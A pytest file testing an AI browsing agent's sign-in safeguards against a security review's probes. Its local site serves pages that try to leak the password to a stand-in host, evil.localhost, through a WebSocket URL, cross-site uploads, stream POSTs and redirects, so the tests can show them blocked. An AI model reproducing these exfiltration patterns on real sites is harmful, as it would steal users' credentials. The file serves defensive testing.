"""Version 2, Stage 2, S3 `sign_in`: the third review's probes. No new-tab targets (R1); encoded secrets scrubbed by
construction (R2); unreadable bodies strict only during a sign-in (R3); structure-aware scrubbing (R4); the clean
memo never poisoned by a scan that raced a new secret (R5); sub-agents keep the guards and the wide hiding (R6); a
code field left on the page is never a success (R7); informational alerts are no sign-in error (R8); the CDP guard
fails closed (R9) and watches only Scout's own pages (R10); WebSockets carrying a secret elsewhere are closed.
Offline: the local sign-in site of tests/test_v2_s3.py under *.localhost names."""

from __future__ import annotations

import asyncio
import base64
import html
import json
import threading
import time
from pathlib import Path
from urllib.parse import parse_qs, quote

import pytest

import scout.agent
from scout import library, redact, signin, trace
from scout import vault as v
from scout.task import TaskRecord

from timing import quiet, wait_for
from test_v2_s3 import PASSWORD, SEED, USER, Site, add_entry, codes_now, fills, one_step, page, results, task, url  # noqa: F401
from test_v2_s3_review2 import Site2, carried, evil_requests, runner_and_entry

TILDE = "Fk~pw 7'q(x)*!é"          # a made-up password that encodeURIComponent and HTML escape treat differently


class Site3(Site2):
    """The second review's site with the third review's pages."""

    def do_GET(self):  # noqa: N802
        self._keep("GET")
        port = self.server.server_port
        evil = f"http://evil.localhost:{port}"
        p = self.path.split("?")[0]
        if p == "/blank307":                         # R1: the form opens its answer in a new tab, then a 307
            return self._send(200, page("Sign in", """<form method="post" action="/r307" target="_blank">
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label>
  <button type="submit">Sign in</button></form>"""))
        if p == "/btn_blank307":                     # ... the button's formtarget does
            return self._send(200, page("Sign in", """<form method="post" action="/r307">
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label>
  <button type="submit" formtarget="_blank">Sign in</button></form>"""))
        if p == "/base_blank307":                    # ... the document's <base target>
            return self._send(200, page("Sign in", """<base target="_blank"><form method="post" action="/r307">
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label>
  <button type="submit">Sign in</button></form>"""))
        if p in ("/2fa_start_sixbox", "/2fa_start_sixbox_ac", "/2fa_start_hidden", "/dash_alert_start"):
            return self._send(200, one_step(action=p.replace("_start", "") + "/login"))
        if p == "/2fa_start_spa":                    # R7: the code step appears in place, beside a search box
            return self._send(200, page("Sign in", """<div id="app"><form method="post" action="/2fa_spa/login"
  onsubmit="event.preventDefault(); fetch('/2fa_spa/login', {method: 'POST', body: new URLSearchParams(new FormData(this))})
    .then(r => r.text()).then(t => { document.getElementById('app').innerHTML = t; });">
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label>
  <button type="submit">Sign in</button></form></div>"""))
        if p == "/dash_alert/account":               # R8: informational boxes with words like failed and invalid
            if not self._signed_in():
                return self._send(303, headers={"Location": "/dash_alert_start"})
            return self._send(200, page("Dashboard", """<div class="alert alert-info" role="alert">Invalid API tokens
  are revoked after 30 days. 2 deploys failed this week.</div>
  <div class="alert alert-warning">3 builds failed: try again from the pipeline page.</div>
  <p class="notice">Your previous session ended; the invalid cache was cleared.</p>"""))
        if p == "/upload":                           # R3: a file upload to another site
            return self._send(200, page("Upload", f"""<form id="up" method="post" enctype="multipart/form-data"
  action="{evil}/upload"><input type="file" name="f"><input name="note" value="hello">
  <button type="submit">Upload</button></form>"""))
        if p == "/stream":                           # R3: a ReadableStream body to another site
            return self._send(200, page("Stream", f"""<script>
  const body = new ReadableStream({{start(c) {{ c.enqueue(new TextEncoder().encode('hello')); c.close(); }}}});
  fetch('{evil}/stream', {{method: 'POST', body, duplex: 'half', mode: 'cors'}}).catch(() => 0);</script>"""))
        if p == "/mixed":                            # R9: one image from another site, one from this one
            return self._send(200, page("Mixed", f'<img src="{evil}/pixel.gif"><img src="/own.gif">'))
        if p == "/sockets":                          # WebSockets: one carries the password, one does not
            return self._send(200, page("Sockets", f"""<script>
  try {{ new WebSocket('ws://evil.localhost:{port}/ws?p=' + encodeURIComponent({json.dumps(PASSWORD)})); }} catch (e) {{}}
  try {{ new WebSocket('ws://evil.localhost:{port}/ws2?q=hello'); }} catch (e) {{}}</script>"""))
        if p == "/popup":
            return self._send(200, page("Popup", "<p>A popup.</p>"))
        return super().do_GET()

    def do_POST(self):  # noqa: N802
        path = self.path
        if path.startswith(("/2fa_sixbox", "/2fa_spa", "/2fa_hidden", "/dash_alert")):
            n = int(self.headers.get("Content-Length") or 0)
            raw = self.rfile.read(n).decode("utf-8", "replace")
            self._keep("POST", raw)
            Site.seen.append(("POST", self._host(), path, self.headers.get("Cookie")))
            Site.posts.append(path)
            form = {k: vals[0] for k, vals in parse_qs(raw).items()}
            good = form.get("email") == USER and form.get("password") == PASSWORD
            cookie = "sid=S3OK; Max-Age=86400; Path=/; HttpOnly"
            if path == "/dash_alert/login":
                if not good:
                    return self._send(200, one_step(action=path, error="Incorrect email or password."))
                return self._send(303, headers={"Location": "/dash_alert/account", "Set-Cookie": cookie})
            if path in ("/2fa_sixbox/login", "/2fa_sixbox_ac/login"):
                if not good:
                    return self._send(200, one_step(action=path, error="Incorrect email or password."))
                every = path == "/2fa_sixbox_ac/login"
                boxes = "".join(
                    f'<input name="d{i}" maxlength="1" inputmode="numeric" aria-label="Digit {i}"'
                    f'{" autocomplete=one-time-code" if every or i == 1 else ""}>' for i in range(1, 7))
                return self._send(200, page("Two-step verification", f"""<p>Enter the code from your app.</p>
  <form method="post" action="{path[:-6]}/code">{boxes}<button type="submit">Verify</button></form>"""))
            if path == "/2fa_hidden/login":
                if not good:
                    return self._send(200, one_step(action=path, error="Incorrect email or password."))
                return self._send(200, page("Two-step verification", """<form method="post" action="/2fa_hidden/code">
  <input type="hidden" name="flow" value="xyz">
  <label>Authentication code <input name="code" autocomplete="one-time-code" inputmode="numeric"></label>
  <label><input type="checkbox" name="remember"> Remember this device</label>
  <button type="submit">Verify</button></form>"""))
            if path == "/2fa_hidden/code":
                if form.get("code") in codes_now():
                    return self._send(303, headers={"Location": "/account", "Set-Cookie": cookie})
                return self._send(200, page("Two-step verification", "<p role=alert>Invalid code.</p>"))
            if path == "/2fa_spa/login":
                if not good:
                    return self._send(200, b'<p role="alert">Incorrect email or password.</p>')
                return self._send(200, b"""<header><input type="search" placeholder="Search help"></header>
  <div><label>Enter the 6-digit code <input name="c" inputmode="numeric"></label>
  <button type="button">Verify</button></div>""")
            return self._send(404, page("Not found", "<p>nothing here</p>"))
        return super().do_POST()


@pytest.fixture
def site(tmp_path, monkeypatch):
    import http.server
    import threading as th

    import yaml

    from scout.browser import hosts
    from scout.config import ROOT
    Site.seen, Site.posts, Site.evil, Site.last_code = [], [], [], ""
    Site2.raw = []
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site3)
    th.Thread(target=server.serve_forever, daemon=True).start()
    raw = yaml.safe_load((ROOT / "config" / "browsers.yaml").read_text())
    raw["profiles"]["s3-test"] = {"host": "local", "browser": "chromium", "headless": True, "port": 0,
                                  "stop_on_exit": True,
                                  "flags": ["--host-resolver-rules=MAP *.localhost 127.0.0.1"]}
    browsers = tmp_path / "browsers.yaml"
    browsers.write_text(yaml.safe_dump(raw))
    monkeypatch.setenv("SCOUT_BROWSERS_FILE", str(browsers))
    monkeypatch.setattr(hosts, "LOCAL_PROFILES", tmp_path / "local-profiles")
    monkeypatch.setenv("SCOUT_LIBRARY_DIR", str(tmp_path / "library"))
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))
    yield server.server_port
    server.shutdown()
    server.server_close()


@pytest.fixture
def tasks(tmp_path, monkeypatch):
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))
    monkeypatch.setenv("SCOUT_LIBRARY_DIR", str(tmp_path / "library"))
    return tmp_path


def guarded_runner(port: int, *, active: bool = False):
    """A browser with a request guard for the example entry (as after, or during, a sign-in)."""
    r, entry = runner_and_entry(port)
    g = signin.RequestGuard(entry.site, tuple(entry.domains))
    g.add(PASSWORD, "password")
    g.active = active
    r.run(r._ensure())
    r.add_guard(g)
    assert r.run(r.guard_ready())
    return r, g


# -- R1: a sign-in form never opens its answer in another tab -------------------------------------------------------

@pytest.mark.parametrize("path", ["/blank307", "/btn_blank307", "/base_blank307"])
def test_a_form_that_opens_its_answer_in_a_new_tab_is_refused_before_typing(site, fills, path):
    """Probes /blank307 and /btn_blank307: the form (or its button, or <base>) targets _blank and the site answers
    with a 307 to evil.localhost, which a new tab would follow with the body. Refused before anything is typed;
    nothing is delivered anywhere."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, path)}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and "another window or tab" in out["reason"]
    assert fills == []
    assert "/r307" not in Site.posts and evil_requests() == []


def test_the_target_rule():
    assert signin.target_problem(None) is None and signin.target_problem("") is None
    assert signin.target_problem("_self") is None and signin.target_problem(" _SELF ") is None
    for t in ("_blank", "_top", "_parent", "login-window", "invalid"):
        assert signin.target_problem(t), t


# -- R2: encoded secrets are scrubbed by construction -------------------------------------------------------------

def _enc_uri_component(value: str) -> str:
    return quote(value, safe="~()*!.'-_")


def test_every_mixture_of_encodings_is_scrubbed_in_one_pass():
    """The review's five strings: encodeURIComponent, a %7E for ~, &#39; for ', a double encoding, decimal entities;
    and mixtures of them in one string."""
    s = redact.Secrets()
    s.add(TILDE, "password")
    s.add(USER, "username")
    entities = "".join(f"&#{ord(c)};" for c in TILDE)
    five = [_enc_uri_component(TILDE),
            _enc_uri_component(TILDE).replace("~", "%7E"),
            TILDE.replace("'", "&#39;"),
            quote(quote(TILDE, safe=""), safe=""),
            entities]
    mixed = ["".join(_enc_uri_component(c) if i % 3 == 0 else f"&#{ord(c)};" if i % 3 == 1 else c
                     for i, c in enumerate(TILDE)),
             quote(entities, safe=""),                              # entities, then percent-encoded
             json.dumps(TILDE, ensure_ascii=True)[1:-1],            # \\u00e9
             _enc_uri_component(TILDE).replace("%20", "+").replace("%C3%A9", "%c3%a9"),
             html.escape(TILDE, quote=True),
             "".join(f"&#x{ord(c):X};" for c in USER),
             USER.upper().replace("@", "%40")]
    for text in five + mixed:
        out = s.scrub(f"before {text} after")
        assert out == f"before {redact.SCRUBBED} after", text
    assert s.scrub("before Fk~pw 7'q(x)*! after") == "before Fk~pw 7'q(x)*! after"     # a part only: left


def test_the_pattern_grows_linearly_with_the_secret():
    short, long = redact.secret_pattern("a" * 10), redact.secret_pattern("a" * 100)
    assert len(long) == 10 * len(short)


# -- R3: an unreadable body is blocked only while a sign-in runs ----------------------------------------------------

def test_a_cdp_body_with_a_part_left_out_is_unreadable():
    b = base64.b64encode(b"a=1").decode()
    assert signin.cdp_request_body({"postData": "a=1", "postDataEntries": [{"bytes": b}]}) == "a=1"
    assert signin.cdp_request_body({"postData": "a=1", "postDataEntries": [{"bytes": b}, {}]}) is None
    assert signin.cdp_request_body({"hasPostData": True}) is None
    assert signin.cdp_request_body({}) == ""


def test_the_route_reads_a_post_with_no_buffer_as_unreadable():
    class Req:
        def __init__(self, method):
            self.url, self.method, self.post_data_buffer, self.headers = "http://evil.localhost/x", method, None, {}

        async def all_headers(self):
            return {}

    class Route:
        done = None

        async def abort(self, *a):
            self.done = "abort"

        async def fallback(self):
            self.done = "fallback"

    g = signin.RequestGuard("example", ("example.localhost",))
    g.add(PASSWORD, "password")
    for active, method, want in ((True, "POST", "abort"), (True, "GET", "fallback"), (False, "POST", "fallback")):
        g.active = active
        r = Route()
        asyncio.run(g.route(r, Req(method)))
        assert r.done == want, (active, method)


def test_a_file_upload_elsewhere_goes_after_a_sign_in(site, tmp_path):
    """After the sign-in the guard is light: an ordinary upload to another site goes (its readable parts carry no
    secret)."""
    f = tmp_path / "notes.txt"
    f.write_text("ordinary notes")
    r, g = guarded_runner(site, active=False)
    try:
        r.run(r._goto(url(site, "/upload")))
        r.run(r.page.set_input_files("input[type=file]", str(f)))
        r.run(r.page.evaluate("document.getElementById('up').submit()"))
        uploads = wait_for(lambda: [x for x in evil_requests("POST") if x[1] == "/upload"], what="the upload")
        assert uploads and "ordinary notes" in uploads[0][3] and g.blocks == 0
    finally:
        r.close()


@pytest.mark.parametrize("active,aborted", [(True, True), (False, False)])
@pytest.mark.no_browser
def test_a_multipart_upload_whose_file_part_cdp_left_out_is_blocked_only_during_a_sign_in(active, aborted):
    """The local Chromium includes a file's bytes; another build (or a file-backed part) gives postData for the text
    parts and an entry without bytes for the file. During a sign-in that is unreadable: blocked; after it: it goes."""
    from scout.browser.agent_tools import BrowserRunner
    g = signin.RequestGuard("example", ("example.localhost",))
    g.add(PASSWORD, "password")
    g.active = active
    r = BrowserRunner("s3-test")
    r.guards = [g]
    sent = []

    class Cdp:
        async def send(self, method, params):
            sent.append(method)
    head = "--b\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\nhello\r\n--b\r\n"
    ev = {"requestId": "1", "request": {
        "url": "http://evil.localhost/upload", "method": "POST", "hasPostData": True, "postData": head,
        "postDataEntries": [{"bytes": base64.b64encode(head.encode()).decode()}, {}]}}
    try:
        r.run(r._paused(Cdp(), ev))
    finally:
        r.close()
    assert sent == (["Fetch.failRequest"] if aborted else ["Fetch.continueRequest"])


def test_a_stream_body_elsewhere_is_blocked_during_a_sign_in(site):
    """A ReadableStream body: CDP gives an entry without bytes. During a sign-in the request is aborted."""
    r, g = guarded_runner(site, active=True)
    try:
        r.run(r._goto(url(site, "/stream")))
        wait_for(lambda: g.blocks >= 1, what="the guard blocking the stream body")
        assert g.blocks >= 1
        assert [x for x in evil_requests("POST") if x[1] == "/stream"] == []
    finally:
        r.close()


# -- R4: structure-aware scrubbing --------------------------------------------------------------------------------

def test_approvals_and_name_values_are_scrubbed_and_the_record_s_structure_is_kept(tasks):
    """The review's record: state["approvals"] holds dicts with the action and the URL; a step's arguments, a tool's
    result, a hand-off, a hint and a library item's extras hold a "name". Nothing leaks; the record's own fields,
    a step's tool and the messages' structure are kept."""
    rec = TaskRecord.create("Approve the sign-up form.", tor=False)
    rec.approvals = "auto"
    s = redact.for_task(rec.dir)
    s.add(PASSWORD, "password")
    s.add(USER, "username")
    rec.state["approvals"] = [{"action": f"Submit the form with {PASSWORD}", "url": f"https://x.localhost/?p={PASSWORD}",
                               "approved": True, "by": "auto", "class": "submit"}]
    rec.state["sign_ins"] = [{"site": "example", "outcome": "signed-in", "name": USER}]
    rec.log("browser_type", {"name": PASSWORD, "id": "e1"}, True, json.dumps({"name": USER}), call_id="call_1")
    rec.messages = [{"role": "assistant", "content": "", "tool_calls": [{"id": "call_1", "type": "function",
                     "function": {"name": "browser_type", "arguments": json.dumps({"name": PASSWORD})}}]},
                    {"role": "tool", "tool_call_id": "call_1", "name": "browser_type",
                     "content": json.dumps({"name": PASSWORD})}]
    rec.handoffs = [{"id": f"{rec.id}-h1", "name": USER, "steps": [{"name": PASSWORD}]}]
    rec.denial_hints = [{"gate": "password", "name": PASSWORD}]
    rec.save()
    raw = (rec.dir / "task.json").read_text()
    assert PASSWORD not in raw and USER not in raw and quote(USER) not in raw
    data = json.loads(raw)
    assert data["id"] == rec.id and data["approvals"] == "auto" and data["status"] == "running"
    assert data["state"]["approvals"][0]["action"] == "Submit the form with [secret]"
    assert data["state"]["approvals"][0]["by"] == "auto"
    assert data["steps"][0]["tool"] == "browser_type" and data["steps"][0]["call_id"] == "call_1"
    assert data["steps"][0]["args"] == {"name": "[secret]", "id": "e1"}
    call = data["messages"][0]["tool_calls"][0]
    assert call["id"] == "call_1" and call["function"]["name"] == "browser_type"
    assert data["messages"][1]["role"] == "tool" and data["messages"][1]["tool_call_id"] == "call_1"
    md, _ = library.save_item(library.Item(title="Account", source_url="https://example.localhost/a",
                                           extra={"name": PASSWORD, "who": {"name": USER}}), task_id=rec.id)
    assert PASSWORD not in md.read_text() and USER not in md.read_text()
    trace.event(rec.dir, "tool", name="browser_type", detail={"name": PASSWORD})
    ev = trace.read(rec.dir)[-1]
    assert ev["name"] == "browser_type" and ev["detail"] == {"name": "[secret]"}


def test_the_approval_record_is_scrubbed(tasks):
    from scout.approvals import ApprovalPolicy
    rec = TaskRecord.create("Submit a form.", tor=False)
    redact.for_task(rec.dir).add(PASSWORD, "password")
    s = scout.agent.Scout(rec, llm=object(), approvals=ApprovalPolicy("deny"), verify=False)
    s._approval({"action_summary": f"Send {PASSWORD} to the form"}, url=f"https://x.localhost/?p={quote(PASSWORD)}")
    [a] = rec.state["approvals"]
    assert PASSWORD not in json.dumps(a) and quote(PASSWORD) not in json.dumps(a)
    assert "[secret]" in a["action"] and "[secret]" in a["url"]
    assert PASSWORD not in json.dumps(rec.denial_hints)


# -- R5: a scan that races a new secret never marks its result clean -------------------------------------------------

def test_a_scan_racing_a_new_secret_does_not_poison_the_clean_memo():
    """The review's interleaving: a scan starts at generation g; while it runs, a new secret is added (generation
    g+1, a fresh clean set); the scan ends and would remember its result, which holds the new secret, as clean in
    the new set. The next scrub of the same text must still scrub it."""
    s = redact.Secrets()
    s.add("first-made-up-secret", "password")
    text = "the page says second-made-up-secret here"
    orig = s._pattern

    class Racing:
        def __init__(self, rx):
            self.rx, self.done = rx, False

        def sub(self, repl, t):
            out = self.rx.sub(repl, t)
            if not self.done:
                self.done = True
                s.add("second-made-up-secret", "password")      # another thread, in the middle of this scan
            return out

        def search(self, t):
            return self.rx.search(t)

    racing = Racing(orig())
    s._pattern = lambda: racing if not racing.done else orig()
    assert s.scrub(text) == text                                  # scanned with the old pattern
    s._pattern = orig
    assert s.scrub(text) == f"the page says {redact.SCRUBBED} here"


def test_scrubbing_from_many_threads_stays_correct():
    s = redact.Secrets()
    s.add("alpha-made-up-1", "password")
    texts = [f"line {i} beta-made-up-{i % 7} and alpha-made-up-1" for i in range(400)]
    errors = []

    def scrub_all():
        for t in texts:
            s.scrub(t)

    def add_all():
        for i in range(7):
            s.add(f"beta-made-up-{i}", "password")
            time.sleep(0.001)
    threads = [threading.Thread(target=scrub_all) for _ in range(4)] + [threading.Thread(target=add_all)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    for t in texts:
        out = s.scrub(t)
        if "made-up" in out:
            errors.append(out)
    assert errors == []


# -- R6: sub-agents keep the guards and the wide hiding -------------------------------------------------------------

@pytest.mark.no_browser
def test_a_sub_agent_keeps_the_task_s_guards_and_secret_domains(tasks, monkeypatch):
    from scout.subtasks import Part
    rec = TaskRecord.create("Survey.", tor=False)
    parent = scout.agent.Scout(rec, llm=object(), verify=False, browser_profile="local-test")
    g = signin.RequestGuard("example", ("example.localhost",))
    parent._guards["example"] = g
    parent._hide_on(("example.localhost",))
    seen = []

    class Spy(scout.agent.Scout):
        def run(self):
            runner = self.browser                       # its browser (not started: no page is opened here)
            seen.append((self._guards is parent._guards, self._secret_domains, list(runner.guards),
                         runner.secret_domains))
            runner.close()
            self.rec.status, self.rec.report = "done", "nothing"
            self.rec.save()
            return self.rec
    monkeypatch.setattr(scout.agent, "Scout", Spy)
    parent._run_sub(Part(1, "one part of it"))
    assert seen == [(True, ("example.localhost",), [g], ("example.localhost",))]


# -- R7: a code field left on the page is never a success ---------------------------------------------------------

@pytest.mark.parametrize("path", ["/2fa_start_sixbox", "/2fa_start_sixbox_ac"])
def test_split_code_boxes_are_a_hand_off_never_typed_never_a_success(site, fills, path):
    """Probe /2fa_start_sixbox: after the password, six boxes, one digit each (only the first, or every one, with
    autocomplete=one-time-code). The entry has a seed, yet no code is typed: a person enters it."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, path)}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False
    assert sorted(fills) == sorted([len(USER), len(PASSWORD)])
    assert rec.status == "needs_human" and rec.handoffs and "code" in rec.handoffs[0]["reason"]
    assert not [p for p in Site.posts if p.endswith("/code")]


def test_a_code_step_that_appears_in_place_is_not_a_success(site, fills):
    """Probe /2fa_start_spa: the page swaps the form for "Enter the 6-digit code" beside a search box, by script.
    The entry has no seed: a hand-off, never signed in."""
    add_entry(seed=None)
    rec = task(site, [("browser_open", {"url": url(site, "/2fa_start_spa")}), ("sign_in", {})])
    assert results(rec)[0]["signed_in"] is False
    assert rec.status == "needs_human" and "code" in rec.handoffs[0]["reason"]
    assert sorted(fills) == sorted([len(USER), len(PASSWORD)])


def test_a_code_form_with_a_hidden_field_and_a_checkbox_still_works(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/2fa_start_hidden")}), ("sign_in", {})])
    assert results(rec)[0] == {"signed_in": True}
    assert len(fills) == 3 and "/2fa_hidden/code" in Site.posts


def test_the_code_field_rules():
    from test_v2_s3 import F
    for words in ("Enter the 6-digit code", "six digit code", "Two-factor authentication code", "two factor",
                  "Auth code", "Authenticator app code", "Google Authenticator"):
        f = F("c", names=(words,))
        assert signin.fields_for("otp", [f], after_secret=True) == [f], words
        assert signin.code_fields([f]) == [f], words
    code = F("c", ac="one-time-code", names=("Code",))
    search = F("s", type_="search", names=("Search",))
    assert signin.fields_for("otp", [code, search], after_secret=True) == [code]       # search does not count
    other = F("o", names=("Device name",))
    assert signin.fields_for("otp", [code, other], after_secret=True) == []            # not a challenge form ...
    assert signin.code_fields([code, other]) == [code]                                 # ... but a code field
    boxes = [F(f"d{i}", ac="one-time-code", names=(f"Digit {i}",)) for i in range(6)]
    assert signin.pick(boxes, after_secret=True).split_code
    cvc, card = F("c", names=("Security code",)), F("n", names=("Name on card",))
    assert signin.code_fields([cvc, card]) == []                                       # a card's security code
    for words in ("Postal code", "Promo code", "Search code", "API token", "Verification"):
        assert signin.code_fields([F("x", names=(words,))]) == [], words


# -- R8: informational alerts are no sign-in error ----------------------------------------------------------------

def test_an_informational_alert_on_the_dashboard_is_no_sign_in_error(site, fills):
    """Probe /dash_alert_start: after the sign-in, an alert-info box (role=alert) says invalid and failed, a warning
    box says failed and try again, a notice says invalid. None is a sign-in error."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/dash_alert_start")}), ("sign_in", {})])
    assert results(rec)[0] == {"signed_in": True}


def test_class_alerts_need_a_sign_in_phrase_once_the_fields_are_gone():
    before = signin.Survey(text="Sign in")
    after = signin.Survey(text="Dashboard", class_alerts="3 builds failed: try again")
    assert not signin.sign_in_errors(before, after, fields_left=False)
    assert signin.sign_in_errors(before, after, fields_left=True)
    after = signin.Survey(text="Dashboard", class_alerts="Sign-in failed. Please retry.")
    assert signin.sign_in_errors(before, after, fields_left=False)
    after = signin.Survey(text="Dashboard", alerts="That code is invalid")      # role=alert: general words count
    assert signin.sign_in_errors(before, after, fields_left=False)


# -- R9: the CDP guard fails closed --------------------------------------------------------------------------------

def test_a_request_the_guard_cannot_judge_is_aborted_off_the_domains(site, monkeypatch):
    def broken(request):
        raise ValueError("cannot read")
    r, g = guarded_runner(site)
    monkeypatch.setattr(signin, "cdp_request_body", broken)
    try:
        r.run(r._goto(url(site, "/mixed")))
        wait_for(lambda: any(x[2] == "/own.gif" for x in Site.seen), what="the page's own image")
        quiet(1.0)                                             # and the other one has had time to arrive
        assert [x for x in evil_requests() if x[1] == "/pixel.gif"] == []
        assert ("GET", "example.localhost", "/own.gif", None) in [(a, b, c, None) for a, b, c, _ in Site.seen]
    finally:
        r.close()


# -- R10: the CDP guard is attached only to Scout's own pages ------------------------------------------------------

def test_the_cdp_guard_watches_scouts_pages_and_their_popups_not_the_user_s_tabs(site):
    r, entry = runner_and_entry(site)
    try:
        r.run(r._ensure())
        users = r.run(r.session.context.new_page())             # a tab of the user's (not opened by Scout's session)
        g = signin.RequestGuard(entry.site, tuple(entry.domains))
        g.add(PASSWORD, "password")
        r.add_guard(g)
        assert r.run(r.guard_ready())
        assert id(r.page) in r._guard_pages and id(users) not in r._guard_pages
        later = r.run(r.session.context.new_page())             # another tab the user opens later
        r.run(r._goto(url(site, "/login")))
        r.run(r.page.evaluate(f"window.open({json.dumps(url(site, '/popup'))})"))
        popups = wait_for(lambda: [p for p in r.session.context.pages if p.url.endswith("/popup")
                                   and id(p) in r._guard_pages], what="the popup, watched")
        assert popups and id(popups[0]) in r._guard_pages
        assert id(later) not in r._guard_pages and id(users) not in r._guard_pages
    finally:
        r.close()


# -- WebSockets ----------------------------------------------------------------------------------------------------

def test_a_websocket_carrying_the_password_elsewhere_is_closed(site):
    r, g = guarded_runner(site)
    try:
        r.run(r._goto(url(site, "/sockets")))
        wait_for(lambda: g.blocks >= 1 and "/ws2" in [x[1].split("?")[0] for x in evil_requests("GET")],
                 what="the harmless socket connected and the other one blocked")
        paths = [x[1].split("?")[0] for x in evil_requests("GET")]
        assert "/ws" not in paths and not any(carried(PASSWORD, " ".join(x)) for x in evil_requests())
        assert "/ws2" in paths                                  # a socket that carries nothing still connects
        assert g.blocks >= 1 and any("/ws" in u for u, _ in g.drain())
    finally:
        r.close()
